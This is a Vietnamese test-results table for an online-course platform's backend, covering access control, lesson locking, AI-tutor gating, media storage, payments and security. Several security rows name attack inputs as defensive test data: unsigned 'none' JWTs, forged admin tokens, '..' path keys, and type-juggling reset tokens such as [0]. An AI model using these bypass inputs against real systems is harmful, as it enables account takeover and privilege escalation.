| INS-10 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | put () => `/api/instructor/courses/${course.id}` → 404 | ✅ Đạt | 3 |
| INS-11 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | delete () => `/api/instructor/courses/${course.id}` → 404 | ✅ Đạt | 3 |
| INS-12 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | post () => `/api/instructor/courses/${course.id}/submit` → 404 | ✅ Đạt | 3 |
| INS-13 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | get () => `/api/instructor/courses/${course.id}/lessons` → 404 | ✅ Đạt | 3 |
| INS-14 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | post () => `/api/instructor/courses/${course.id}/lessons` → 404 | ✅ Đạt | 3 |
| INS-15 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | put () => `/api/instructor/lessons/${lesson.id}` → 404 | ✅ Đạt | 2 |
| INS-16 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | delete () => `/api/instructor/lessons/${lesson.id}` → 404 | ✅ Đạt | 3 |
| INS-17 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | get () => `/api/instructor/lessons/${lesson.id}/quiz` → 404 | ✅ Đạt | 4 |
| INS-18 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | put () => `/api/instructor/quizzes/${quizId}` → 404 | ✅ Đạt | 4 |
| INS-19 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | delete () => `/api/instructor/quizzes/${quizId}` → 404 | ✅ Đạt | 3 |
| INS-20 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | post () => `/api/instructor/quizzes/${quizId}/questions` → 404 | ✅ Đạt | 5 |
| INS-21 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | put () => `/api/instructor/quiz-questions/${questionId}` → 404 | ✅ Đạt | 5 |
| INS-22 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | delete () => `/api/instructor/quiz-questions/${questionId}` → 404 | ✅ Đạt | 4 |
| INS-23 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | dữ liệu của A không bị thay đổi sau các request trên | ✅ Đạt | 2 |
| INS-24 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | sắp xếp bài học có lẫn bài của người khác → 404 | ✅ Đạt | 8 |
| INS-25 | Giảng viên & duyệt khóa học | Chống IDOR — giảng viên B không đụng được dữ liệu của A | gán bài học vào section của khóa học khác → 400 | ✅ Đạt | 5 |
| INS-26 | Giảng viên & duyệt khóa học | Quy trình gửi duyệt → duyệt / từ chối | khóa học chưa có bài học → không gửi duyệt được | ✅ Đạt | 5 |
| INS-27 | Giảng viên & duyệt khóa học | Quy trình gửi duyệt → duyệt / từ chối | bài học chưa có nội dung lẫn video → không gửi duyệt được, báo tên bài | ✅ Đạt | 7 |
| INS-28 | Giảng viên & duyệt khóa học | Quy trình gửi duyệt → duyệt / từ chối | bài chỉ có video đã mã hóa xong (chưa có nội dung) vẫn gửi duyệt được | ✅ Đạt | 7 |
| INS-29 | Giảng viên & duyệt khóa học | Quy trình gửi duyệt → duyệt / từ chối | gửi duyệt → PENDING_REVIEW, admin nhận thông báo, khóa chỉnh sửa, chưa hiện công khai | ✅ Đạt | 16 |
| INS-30 | Giảng viên & duyệt khóa học | Quy trình gửi duyệt → duyệt / từ chối | admin duyệt → PUBLISHED, hiện công khai kèm thông tin giảng viên, giảng viên được báo | ✅ Đạt | 12 |
| INS-31 | Giảng viên & duyệt khóa học | Quy trình gửi duyệt → duyệt / từ chối | từ chối bắt buộc có lý do; giảng viên thấy lý do; gửi lại thì lý do được xóa | ✅ Đạt | 17 |
| INS-32 | Giảng viên & duyệt khóa học | Quy trình gửi duyệt → duyệt / từ chối | duyệt khóa học không ở trạng thái chờ duyệt → 409 | ✅ Đạt | 4 |
| INS-33 | Giảng viên & duyệt khóa học | Quy trình gửi duyệt → duyệt / từ chối | chỉ ADMIN được duyệt | ✅ Đạt | 4 |
| INS-34 | Giảng viên & duyệt khóa học | Khóa học đã xuất bản | không đổi được giá / tên | ✅ Đạt | 5 |
| INS-35 | Giảng viên & duyệt khóa học | Khóa học đã xuất bản | gửi lại nguyên giá cũ + đổi mô tả ngắn → được | ✅ Đạt | 5 |
| INS-36 | Giảng viên & duyệt khóa học | Khóa học đã xuất bản | không xóa được | ✅ Đạt | 4 |
| INS-37 | Giảng viên & duyệt khóa học | Admin quản lý giảng viên | đổi role USER → INSTRUCTOR | ✅ Đạt | 7 |
| INS-38 | Giảng viên & duyệt khóa học | Admin quản lý giảng viên | role không hợp lệ → 400 | ✅ Đạt | 5 |
| INS-39 | Giảng viên & duyệt khóa học | Admin quản lý giảng viên | gán khóa học cho giảng viên → đồng bộ instructor_name; gán cho USER → 400 | ✅ Đạt | 12 |
| INS-40 | Giảng viên & duyệt khóa học | Admin quản lý giảng viên | lọc khóa học chờ duyệt + đếm pendingReview | ✅ Đạt | 6 |
| INS-41 | Giảng viên & duyệt khóa học | Admin quản lý giảng viên | kéo-thả sắp xếp khóa học hoạt động (trước đây route bị /:id chặn) | ✅ Đạt | 7 |
| INSTRUCTORS-LIST-01 | instructors-list.test.js | — | chỉ người có khóa xuất bản, không lộ email / tài khoản ngân hàng | ✅ Đạt | 34 |
| LESSON-ACCESS-01 | lesson-access.test.js | Khóa bài chưa tới lượt | mới ghi danh: chỉ bài đầu mở; bài sau trả 403 LESSON_LOCKED kèm bài cần học | ✅ Đạt | 736 |
| LESSON-ACCESS-02 | lesson-access.test.js | Khóa bài chưa tới lượt | get [Function anonymous] bị chặn | ✅ Đạt | 767 |
| LESSON-ACCESS-03 | lesson-access.test.js | Khóa bài chưa tới lượt | get [Function anonymous] bị chặn | ✅ Đạt | 716 |
| LESSON-ACCESS-04 | lesson-access.test.js | Khóa bài chưa tới lượt | get [Function anonymous] bị chặn | ✅ Đạt | 714 |
| LESSON-ACCESS-05 | lesson-access.test.js | Khóa bài chưa tới lượt | get [Function anonymous] bị chặn | ✅ Đạt | 687 |
| LESSON-ACCESS-06 | lesson-access.test.js | Khóa bài chưa tới lượt | get [Function anonymous] bị chặn | ✅ Đạt | 719 |
| LESSON-ACCESS-07 | lesson-access.test.js | Khóa bài chưa tới lượt | post [Function anonymous] bị chặn | ✅ Đạt | 719 |
| LESSON-ACCESS-08 | lesson-access.test.js | Khóa bài chưa tới lượt | get [Function anonymous] bị chặn | ✅ Đạt | 714 |
| LESSON-ACCESS-09 | lesson-access.test.js | Khóa bài chưa tới lượt | put [Function anonymous] bị chặn | ✅ Đạt | 752 |
| LESSON-ACCESS-10 | lesson-access.test.js | Khóa bài chưa tới lượt | post [Function anonymous] bị chặn | ✅ Đạt | 696 |
| LESSON-ACCESS-11 | lesson-access.test.js | Khóa bài chưa tới lượt | không nộp được quiz của bài đang khóa → không hoàn thành vượt được | ✅ Đạt | 696 |
| LESSON-ACCESS-12 | lesson-access.test.js | Khóa bài chưa tới lượt | hoàn thành bài này thì bài kế mở, bài sau nữa vẫn khóa | ✅ Đạt | 754 |
| LESSON-ACCESS-13 | lesson-access.test.js | Khóa bài chưa tới lượt | giảng viên chèn bài mới phía trước: bài đã mở không bị khóa lại | ✅ Đạt | 735 |
| LESSON-ACCESS-14 | lesson-access.test.js | Khóa bài chưa tới lượt | bài ẩn không chặn đường | ✅ Đạt | 744 |
| LESSON-ACCESS-15 | lesson-access.test.js | Khóa bài chưa tới lượt | giảng viên sở hữu và admin không bị khóa; người chưa mua nhận 403 thường | ✅ Đạt | 713 |
| LESSON-ACCESS-16 | lesson-access.test.js | Khóa bài chưa tới lượt | SEQUENTIAL_LESSONS=false → học tự do | ✅ Đạt | 692 |
| LESSON-ACCESS-17 | lesson-access.test.js | Khóa bài chưa tới lượt | "Học tiếp" và "Vào học" trỏ bài đầu tiên chưa xong theo thứ tự mục lục | ✅ Đạt | 718 |
| LESSON-ACCESS-18 | lesson-access.test.js | Trợ lý AI không dạy trước bài đang khóa | nguồn trích và tìm kiếm không chứa nội dung bài khóa; học tới thì có | ✅ Đạt | 732 |
| LESSON-ACCESS-19 | lesson-access.test.js | Trợ lý AI không dạy trước bài đang khóa | hỏi từ trang học: prompt chỉ có TÊN bài sau, không có nội dung | ✅ Đạt | 721 |
| LESSON-ACCESS-20 | lesson-access.test.js | Trợ lý AI không dạy trước bài đang khóa | AI từ chối nhầm câu hỏi về bài sau → máy chủ thay bằng lời chỉ tới bài đó; lạc đề thật thì giữ nguyên | ✅ Đạt | 685 |
| LESSON-ACCESS-21 | lesson-access.test.js | Trợ lý AI không dạy trước bài đang khóa | AI vẫn viết code dạy trước bài sau → máy chủ cắt, học viên không nhận được code ở bất kỳ sự kiện nào | ✅ Đạt | 711 |
| LESSON-ACCESS-22 | lesson-access.test.js | Trợ lý AI không dạy trước bài đang khóa | câu hỏi thường có code thì không bị cắt | ✅ Đạt | 709 |
| LESSON-ACCESS-23 | lesson-access.test.js | Trợ lý AI không dạy trước bài đang khóa | không mở được hội thoại gắn với bài đang khóa | ✅ Đạt | 798 |
| LESSON-ACCESS-24 | lesson-access.test.js | GET /api/instructors/:id | khách xem được hồ sơ, khóa đã xuất bản, tên bài đang hiển thị; không lộ thông tin riêng | ✅ Đạt | 726 |
| LESSON-ACCESS-25 | lesson-access.test.js | GET /api/instructors/:id | học viên thường, tài khoản khóa, admin không đứng lớp, id sai → 404 | ✅ Đạt | 729 |
| LESSON-VISIBILITY-01 | lesson-visibility.test.js | Xóa bài học | khóa có học viên nhưng bài chưa ai học → xóa thật được | ✅ Đạt | 29 |
| LESSON-VISIBILITY-02 | lesson-visibility.test.js | Xóa bài học | bài đã có học viên học → 409 kèm số học viên, gợi ý ẩn; bài vẫn còn | ✅ Đạt | 25 |
| LESSON-VISIBILITY-03 | lesson-visibility.test.js | Xóa bài học | thảo luận của chính giảng viên không tính là dữ liệu học viên | ✅ Đạt | 14 |
| LESSON-VISIBILITY-04 | lesson-visibility.test.js | Ẩn / hiện bài học | ẩn: tổng số bài và % tiến độ chỉ tính bài hiển thị; hiện lại → như cũ, dữ liệu không mất | ✅ Đạt | 52 |
| LESSON-VISIBILITY-05 | lesson-visibility.test.js | Ẩn / hiện bài học | học viên không thấy / không mở / không làm được gì với bài đã ẩn; giảng viên vẫn xem được | ✅ Đạt | 53 |
| LESSON-VISIBILITY-06 | lesson-visibility.test.js | Ẩn / hiện bài học | mục lục báo bài có quiz / bài tập; quiz chưa có câu hỏi không tính; không lộ nội dung quiz hay lời giải | ✅ Đạt | 19 |
| LESSON-VISIBILITY-07 | lesson-visibility.test.js | Ẩn / hiện bài học | khóa đang bán phải còn ít nhất 1 bài hiển thị (ẩn và xóa đều bị chặn) | ✅ Đạt | 9 |
| LESSON-VISIBILITY-08 | lesson-visibility.test.js | Ẩn / hiện bài học | khóa nháp: ẩn được cả bài cuối cùng | ✅ Đạt | 10 |
| LESSON-VISIBILITY-09 | lesson-visibility.test.js | Ẩn / hiện bài học | phân quyền & dữ liệu vào: giảng viên khác 404, học viên 403, body sai 400, admin được | ✅ Đạt | 15 |
| LESSON-VISIBILITY-10 | lesson-visibility.test.js | Ẩn / hiện bài học | khóa đang chờ duyệt: không ẩn được (khóa nội dung như khi sửa) | ✅ Đạt | 6 |
| LESSON-VISIBILITY-11 | lesson-visibility.test.js | Ngừng bán khóa học có học viên | admin "xóa" khóa đã có học viên → ARCHIVED; học viên vẫn học tiếp, khóa biến khỏi trang công khai | ✅ Đạt | 19 |
| MED-01 | Video & tài liệu (object storage) | Trang khóa học công khai không lộ link video | GET /api/courses/:slug không trả video_url của bất kỳ bài nào | ✅ Đạt | 9 |
| MED-02 | Video & tài liệu (object storage) | Trang khóa học công khai không lộ link video | bài xem thử lấy link qua /preview; bài trả phí bị chặn | ✅ Đạt | 11 |
| MED-03 | Video & tài liệu (object storage) | Bước 1 — xin presigned URL để upload | chủ khóa học nhận URL có chữ ký, key nằm trong thư mục bài học, hết hạn 15 phút | ✅ Đạt | 9 |
| MED-04 | Video & tài liệu (object storage) | Bước 1 — xin presigned URL để upload | sai định dạng video → 400 | ✅ Đạt | 3 |
| MED-05 | Video & tài liệu (object storage) | Bước 1 — xin presigned URL để upload | PDF giả làm video → 400 | ✅ Đạt | 3 |
| MED-06 | Video & tài liệu (object storage) | Bước 1 — xin presigned URL để upload | file .exe làm tài liệu → 400 | ✅ Đạt | 4 |
| MED-07 | Video & tài liệu (object storage) | Bước 1 — xin presigned URL để upload | quá dung lượng → 400 | ✅ Đạt | 3 |
| MED-08 | Video & tài liệu (object storage) | Bước 1 — xin presigned URL để upload | size không hợp lệ → 400 | ✅ Đạt | 3 |
| MED-09 | Video & tài liệu (object storage) | Bước 1 — xin presigned URL để upload | kind lạ → 400 | ✅ Đạt | 3 |
| MED-10 | Video & tài liệu (object storage) | Bước 1 — xin presigned URL để upload | giảng viên khác → 404; học viên → 403 | ✅ Đạt | 6 |
| MED-11 | Video & tài liệu (object storage) | Bước 1 — xin presigned URL để upload | admin dùng được qua /api/admin | ✅ Đạt | 4 |
| MED-12 | Video & tài liệu (object storage) | Bước 3 — gắn file đã upload vào bài học | key của bài học khác → 400 (không trỏ được sang file người khác) | ✅ Đạt | 5 |
| MED-13 | Video & tài liệu (object storage) | Bước 3 — gắn file đã upload vào bài học | key có ".." → 400 | ✅ Đạt | 2 |
| MED-14 | Video & tài liệu (object storage) | Bước 3 — gắn file đã upload vào bài học | file chưa có trên storage → 400 | ✅ Đạt | 3 |
| MED-15 | Video & tài liệu (object storage) | Bước 3 — gắn file đã upload vào bài học | file thật sai định dạng (đổi Content-Type khi upload) → 400 và bị xóa | ✅ Đạt | 4 |
| MED-16 | Video & tài liệu (object storage) | Bước 3 — gắn file đã upload vào bài học | hợp lệ → lưu video_key; thay video mới thì xóa file cũ | ✅ Đạt | 15 |
| MED-17 | Video & tài liệu (object storage) | Bước 3 — gắn file đã upload vào bài học | thay / gỡ video → xóa phần đã xem của bài chưa xong (video khác thì phải xem lại); bài đã xong giữ nguyên | ✅ Đạt | 39 |
| MED-18 | Video & tài liệu (object storage) | Bước 3 — gắn file đã upload vào bài học | gắn PDF kèm tên file gốc | ✅ Đạt | 9 |
| MED-19 | Video & tài liệu (object storage) | Xem video / tài liệu — chỉ người có quyền nhận link ngắn hạn | video chưa mã hóa HLS: học viên KHÔNG nhận link MP4 (chờ "đang xử lý"); giảng viên sở hữu nhận link ngắn hạn | ✅ Đạt | 24 |
| MED-20 | Video & tài liệu (object storage) | Xem video / tài liệu — chỉ người có quyền nhận link ngắn hạn | video đã mã hóa HLS xong → chỉ có playlist HLS, không cấp link MP4 tải được nguyên file | ✅ Đạt | 10 |
| MED-21 | Video & tài liệu (object storage) | Xem video / tài liệu — chỉ người có quyền nhận link ngắn hạn | link video ngoài (YouTube) không còn được phát, cũng không lưu được qua API | ✅ Đạt | 18 |
| MED-22 | Video & tài liệu (object storage) | Xem video / tài liệu — chỉ người có quyền nhận link ngắn hạn | storage không kết nối được → playlist HLS trả 503 có thông báo, không phải 500 | ✅ Đạt | 9 |
| MED-23 | Video & tài liệu (object storage) | Xem video / tài liệu — chỉ người có quyền nhận link ngắn hạn | chưa mua → 403, không nhận được link | ✅ Đạt | 6 |
| MED-24 | Video & tài liệu (object storage) | Xem video / tài liệu — chỉ người có quyền nhận link ngắn hạn | staffView chỉ bật cho admin / giảng viên sở hữu | ✅ Đạt | 17 |
| MED-25 | Video & tài liệu (object storage) | Xem video / tài liệu — chỉ người có quyền nhận link ngắn hạn | link /learn chia sẻ cho người chưa mua: kể cả bài xem thử cũng không mở được trình phát | ✅ Đạt | 57 |
| MED-26 | Video & tài liệu (object storage) | Xem video / tài liệu — chỉ người có quyền nhận link ngắn hạn | giảng viên sở hữu và admin xem được dù không mua; giảng viên khác thì không | ✅ Đạt | 26 |
| MED-27 | Video & tài liệu (object storage) | Xem video / tài liệu — chỉ người có quyền nhận link ngắn hạn | tài liệu PDF: link 5 phút, mở inline với tên file gốc | ✅ Đạt | 15 |
| MED-28 | Video & tài liệu (object storage) | Dọn file trên storage | gỡ video khỏi bài học → xóa object | ✅ Đạt | 9 |
| MED-29 | Video & tài liệu (object storage) | Dọn file trên storage | xóa bài học → xóa luôn file đính kèm | ✅ Đạt | 19 |
| MED-30 | Video & tài liệu (object storage) | Mục lục trong trình phát | bài học chưa gán section vẫn hiện (nhóm "Bài học khác" ở cuối), không mất khỏi điều hướng | ✅ Đạt | 9 |
| PAYMENT-ISSUES-01 | payment-issues.test.js | Trả tiền rồi đóng trình duyệt, không có callback | job hỏi lại cổng → đơn PAID, mở khóa; chạy lại không xử lý trùng | ✅ Đạt | 49 |
| PAYMENT-ISSUES-02 | payment-issues.test.js | Trả tiền rồi đóng trình duyệt, không có callback | đơn quá 24h nhưng đã trả → mở khóa thay vì tự hủy; chưa trả → hủy kèm lý do | ✅ Đạt | 45 |
| PAYMENT-ISSUES-03 | payment-issues.test.js | Trả tiền rồi đóng trình duyệt, không có callback | cổng không phản hồi → chưa kết luận, không hủy; quá hạn thêm 1 ngày thì hủy | ✅ Đạt | 21 |
| PAYMENT-ISSUES-04 | payment-issues.test.js | Trả tiền rồi đóng trình duyệt, không có callback | học viên bấm "kiểm tra lại" / "thanh toán" / "hủy" khi đã trả → nhận đúng là đã trả, không mở giao dịch mới | ✅ Đạt | 84 |
| PAYMENT-ISSUES-05 | payment-issues.test.js | Trả tiền rồi đóng trình duyệt, không có callback | không kiểm tra được đơn của người khác | ✅ Đạt | 12 |
| PAYMENT-ISSUES-06 | payment-issues.test.js | Trả tiền sau khi đơn đã hủy | không báo "thất bại, trả lại đi": PAID_AFTER_CANCEL, ghi 1 khoản cần xử lý, báo admin + học viên đúng 1 lần | ✅ Đạt | 42 |
| PAYMENT-ISSUES-07 | payment-issues.test.js | Trả tiền sau khi đơn đã hủy | admin mở lại khóa học → PAID đúng giao dịch, giảng viên được ghi nhận phần của mình, xử lý lần 2 → 409 | ✅ Đạt | 61 |
| PAYMENT-ISSUES-08 | payment-issues.test.js | Trả tiền sau khi đơn đã hủy | học viên đã mua lại bằng đơn khác → không mở lại được, khoản vẫn mở để hoàn tiền | ✅ Đạt | 74 |
| PAYMENT-ISSUES-09 | payment-issues.test.js | Trả tiền sau khi đơn đã hủy | chỉ admin xem / xử lý được | ✅ Đạt | 8 |
| PAYMENT-ISSUES-10 | payment-issues.test.js | Trả hai lần cho một đơn | lần 2 → khóa học vẫn mở, ghi khoản DUPLICATE cần hoàn | ✅ Đạt | 33 |
| PAYMENT-ISSUES-11 | payment-issues.test.js | Trả hai lần cho một đơn | admin xác nhận tay khi học viên đã trả qua cổng → ghi nhận giao dịch thật, không thành 2 lần thu | ✅ Đạt | 18 |
| PAYMENT-ISSUES-12 | payment-issues.test.js | Admin hủy đơn đã thanh toán | thiếu lý do → 400; có lý do → gỡ khóa, ghi khoản cần hoàn, giao dịch không biến mất khỏi lịch sử | ✅ Đạt | 98 |
| PAYMENT-ISSUES-13 | payment-issues.test.js | Admin hủy đơn đã thanh toán | kèm mã hoàn tiền → khoản đã xử lý ngay | ✅ Đạt | 19 |
| PAYMENT-ISSUES-14 | payment-issues.test.js | Admin hủy đơn đã thanh toán | xác nhận nhầm, chưa từng nhận tiền → đóng khoản bằng "không cần hoàn" kèm lý do | ✅ Đạt | 27 |
| PAYMENT-ISSUES-15 | payment-issues.test.js | Hàng đợi việc của admin & công nợ giảng viên | đếm khoản tiền đang mở, khóa chờ duyệt và giảng viên chưa được trả | ✅ Đạt | 8 |
| PAYMENT-ISSUES-16 | payment-issues.test.js | Hàng đợi việc của admin & công nợ giảng viên | thu hồi công nợ: không vượt quá số nợ, thu đủ thì số dư về 0 | ✅ Đạt | 53 |
| QUIZ-DELETE-01 | quiz-delete.test.js | Xóa quiz | quiz chưa ai làm → xóa được | ✅ Đạt | 13 |
| QUIZ-DELETE-02 | quiz-delete.test.js | Xóa quiz | quiz đã có học viên làm → 409 kèm lý do, lịch sử làm bài còn nguyên | ✅ Đạt | 8 |
| QUIZ-DELETE-03 | quiz-delete.test.js | Xóa bài học có quiz | quiz chưa ai làm → xóa bài học được (quiz bị xóa theo) | ✅ Đạt | 14 |
| QUIZ-DELETE-04 | quiz-delete.test.js | Xóa bài học có quiz | quiz đã có học viên làm → 409, bài học không bị xóa | ✅ Đạt | 8 |
| PAY-01 | Thanh toán & doanh thu giảng viên | Chia doanh thu | giảng viên nhận (100 − hoa hồng)%, làm tròn đồng; khóa không có giảng viên → nền tảng giữ 100% | ✅ Đạt | 1 |
| PAY-02 | Thanh toán & doanh thu giảng viên | markOrderPaid — một chỗ duy nhất chuyển đơn sang PAID | chụp số liệu doanh thu, tạo enrollment, tăng số học viên | ✅ Đạt | 12 |
| PAY-03 | Thanh toán & doanh thu giảng viên | markOrderPaid — một chỗ duy nhất chuyển đơn sang PAID | đổi tỷ lệ hoa hồng SAU khi bán không làm thay đổi doanh thu cũ | ✅ Đạt | 11 |
| PAY-04 | Thanh toán & doanh thu giảng viên | markOrderPaid — một chỗ duy nhất chuyển đơn sang PAID | gọi 2 lần đồng thời → chỉ 1 lần xử lý (không trùng enrollment / số học viên) | ✅ Đạt | 8 |
| PAY-05 | Thanh toán & doanh thu giảng viên | POST /api/orders/verify — bảo mật callback thanh toán | dev mock (VNPay chưa cấu hình) → PAID; gọi lại lần 2 không xử lý lại | ✅ Đạt | 18 |
| PAY-06 | Thanh toán & doanh thu giảng viên | POST /api/orders/verify — bảo mật callback thanh toán | thông báo thanh toán có đúng mã đơn (trước đây hiển thị "#undefined") | ✅ Đạt | 68 |
| PAY-07 | Thanh toán & doanh thu giảng viên | POST /api/orders/verify — bảo mật callback thanh toán | không có dev_mock khi VNPay chưa cấu hình → 400, đơn vẫn PENDING | ✅ Đạt | 10 |
| PAY-08 | Thanh toán & doanh thu giảng viên | POST /api/orders/verify — bảo mật callback thanh toán | đơn của người khác → 403 | ✅ Đạt | 8 |
| PAY-09 | Thanh toán & doanh thu giảng viên | POST /api/orders/verify — bảo mật callback thanh toán | VNPay ĐÃ cấu hình: gửi dev_mock=1 không còn bỏ qua được kiểm tra chữ ký | ✅ Đạt | 60 |
| PAY-10 | Thanh toán & doanh thu giảng viên | POST /api/orders/verify — bảo mật callback thanh toán | thanh toán thất bại → FAILED; không ghi đè đơn đã PAID | ✅ Đạt | 10 |
| PAY-11 | Thanh toán & doanh thu giảng viên | Doanh thu & chi trả giảng viên | giảng viên thấy đúng doanh thu (bỏ đơn đã hủy), theo ngày và theo khóa | ✅ Đạt | 9 |
| PAY-12 | Thanh toán & doanh thu giảng viên | Doanh thu & chi trả giảng viên | giảng viên khác không thấy doanh thu của người này | ✅ Đạt | 5 |
| PAY-13 | Thanh toán & doanh thu giảng viên | Doanh thu & chi trả giảng viên | chưa có tài khoản ngân hàng → admin không tạo được khoản chi trả | ✅ Đạt | 3 |
| PAY-14 | Thanh toán & doanh thu giảng viên | Doanh thu & chi trả giảng viên | cập nhật tài khoản ngân hàng (kiểm tra số tài khoản) | ✅ Đạt | 13 |
| PAY-15 | Thanh toán & doanh thu giảng viên | Doanh thu & chi trả giảng viên | đơn vừa thanh toán nằm ngay trong danh sách chờ chi trả, rõ khóa / giảng viên / người mua / từng khoản tiền | ✅ Đạt | 8 |
| PAY-16 | Thanh toán & doanh thu giảng viên | Doanh thu & chi trả giảng viên | chi trả theo đơn: server tính tiền; tạo → chờ → đã trả; đơn và 2 phía khớp nhau | ✅ Đạt | 72 |
| PAY-17 | Thanh toán & doanh thu giảng viên | Doanh thu & chi trả giảng viên | 2 admin tạo chi trả cùng lúc → chỉ 1 khoản; không trộn đơn của giảng viên khác | ✅ Đạt | 24 |
| PAY-18 | Thanh toán & doanh thu giảng viên | Doanh thu & chi trả giảng viên | đơn trong khoản chờ chuyển không hủy được; hủy khoản chờ → đơn quay lại chưa chi trả; khoản đã trả không hủy được | ✅ Đạt | 21 |
| PAY-19 | Thanh toán & doanh thu giảng viên | Doanh thu & chi trả giảng viên | đơn bị hủy SAU khi đã chi trả → khấu trừ đúng một lần vào khoản chi trả sau | ✅ Đạt | 45 |
| PAY-20 | Thanh toán & doanh thu giảng viên | Doanh thu & chi trả giảng viên | nhắc giảng viên khai báo ngân hàng: gửi 1 thông báo, nhắc lại không dồn; đã có tài khoản → 409 | ✅ Đạt | 13 |
| PAY-21 | Thanh toán & doanh thu giảng viên | Doanh thu & chi trả giảng viên | học viên xem đơn của mình: biết khóa của giảng viên nào, không thấy số liệu chia tiền | ✅ Đạt | 16 |
| PAY-22 | Thanh toán & doanh thu giảng viên | Doanh thu & chi trả giảng viên | tỷ lệ hoa hồng riêng: 0–100 hoặc null; chỉ áp cho giảng viên | ✅ Đạt | 11 |
| PAY-23 | Thanh toán & doanh thu giảng viên | Doanh thu & chi trả giảng viên | chỉ admin xem đối soát; học viên / giảng viên → 403 | ✅ Đạt | 3 |
| PAY-24 | Thanh toán & doanh thu giảng viên | Phí cổng thanh toán — trừ TRƯỚC khi chia hoa hồng | thanh toán qua cổng: phí = giá × %, giảng viên nhận (giá − phí) × (100 − hoa hồng)% | ✅ Đạt | 11 |
| PAY-25 | Thanh toán & doanh thu giảng viên | Phí cổng thanh toán — trừ TRƯỚC khi chia hoa hồng | tỷ lệ chụp lúc bán: đổi PAYMENT_FEE_PERCENT sau đó không làm đổi đơn cũ | ✅ Đạt | 17 |
| PAY-26 | Thanh toán & doanh thu giảng viên | Phí cổng thanh toán — trừ TRƯỚC khi chia hoa hồng | không qua cổng (admin xác nhận chuyển khoản, seed) → không trừ phí | ✅ Đạt | 5 |
| PAY-27 | Thanh toán & doanh thu giảng viên | Phí cổng thanh toán — trừ TRƯỚC khi chia hoa hồng | báo cáo: giảng viên thấy tổng phí; nền tảng thực giữ = giá bán − phí − phần giảng viên | ✅ Đạt | 9 |
| REVIEW-REPLY-01 | review-reply.test.js | — | đánh giá mới và đánh giá sửa → báo giảng viên (gộp tin chưa đọc); lưu lại y nguyên thì không báo | ✅ Đạt | 803 |
| REVIEW-REPLY-02 | review-reply.test.js | — | trả lời → hiện công khai, học viên được báo một lần; sửa không báo lại; xóa thì mất | ✅ Đạt | 721 |
| REVIEW-REPLY-03 | review-reply.test.js | — | không phải chủ khóa thì không thấy, không trả lời, không xóa được | ✅ Đạt | 779 |
| REVIEW-REPLY-04 | review-reply.test.js | — | đánh giá bị admin ẩn không trả lời được; nội dung trống / quá dài bị từ chối | ✅ Đạt | 727 |
| REVIEW-REPLY-05 | review-reply.test.js | — | khóa đã ngừng bán: học viên vẫn được báo nhưng không kèm link tới trang đã gỡ | ✅ Đạt | 766 |
| REVIEW-REPLY-06 | review-reply.test.js | — | người viết biết đánh giá của mình đang bị ẩn | ✅ Đạt | 750 |
| SEC-01 | Bảo mật | Header bảo mật & CORS | helmet: nosniff, chống clickjacking, ẩn X-Powered-By; ảnh /uploads vẫn dùng được từ FE khác cổng | ✅ Đạt | 4 |
| SEC-02 | Bảo mật | Header bảo mật & CORS | CORS chỉ cho phép đúng origin của FE | ✅ Đạt | 3 |
| SEC-03 | Bảo mật | JWT — không giả mạo được | alg "none" (không chữ ký) → 401 | ✅ Đạt | 2 |
| SEC-04 | Bảo mật | JWT — không giả mạo được | ký bằng secret khác để tự nâng quyền ADMIN → 401 | ✅ Đạt | 5 |
| SEC-05 | Bảo mật | JWT — không giả mạo được | token hết hạn → 401 | ✅ Đạt | 3 |
| SEC-06 | Bảo mật | Đăng ký / mật khẩu | không tự gán role ADMIN khi đăng ký (mass assignment) | ✅ Đạt | 238 |
| SEC-07 | Bảo mật | Đăng ký / mật khẩu | mật khẩu quá ngắn → 400 | ✅ Đạt | 2 |
| SEC-08 | Bảo mật | Đăng ký / mật khẩu | mật khẩu quá 72 byte → 400 | ✅ Đạt | 2 |
| SEC-09 | Bảo mật | Đăng ký / mật khẩu | đổi mật khẩu yếu → 400 | ✅ Đạt | 5 |
| SEC-10 | Bảo mật | Đăng ký / mật khẩu | quên mật khẩu: email có hay không có tài khoản đều trả cùng thông báo (không dò được email) | ✅ Đạt | 9 |
| SEC-11 | Bảo mật | Đăng ký / mật khẩu | token đặt lại mật khẩu chỉ dùng 1 lần, và thu hồi mọi phiên đăng nhập cũ | ✅ Đạt | 442 |
| SEC-12 | Bảo mật | Token không phải chuỗi — MySQL so cột chuỗi với số nên [0] khớp token bất kỳ bắt đầu bằng chữ | reset-password với token [0] → 400, mật khẩu nạn nhân không đổi | ✅ Đạt | 21 |
| SEC-13 | Bảo mật | Token không phải chuỗi — MySQL so cột chuỗi với số nên [0] khớp token bất kỳ bắt đầu bằng chữ | reset-password với token 0 → 400, mật khẩu nạn nhân không đổi | ✅ Đạt | 21 |
| SEC-14 | Bảo mật | Token không phải chuỗi — MySQL so cột chuỗi với số nên [0] khớp token bất kỳ bắt đầu bằng chữ | reset-password với token true → 400, mật khẩu nạn nhân không đổi | ✅ Đạt | 11 |
| SEC-15 | Bảo mật | Token không phải chuỗi — MySQL so cột chuỗi với số nên [0] khớp token bất kỳ bắt đầu bằng chữ | reset-password với token { token: 1 } → 400, mật khẩu nạn nhân không đổi | ✅ Đạt | 12 |
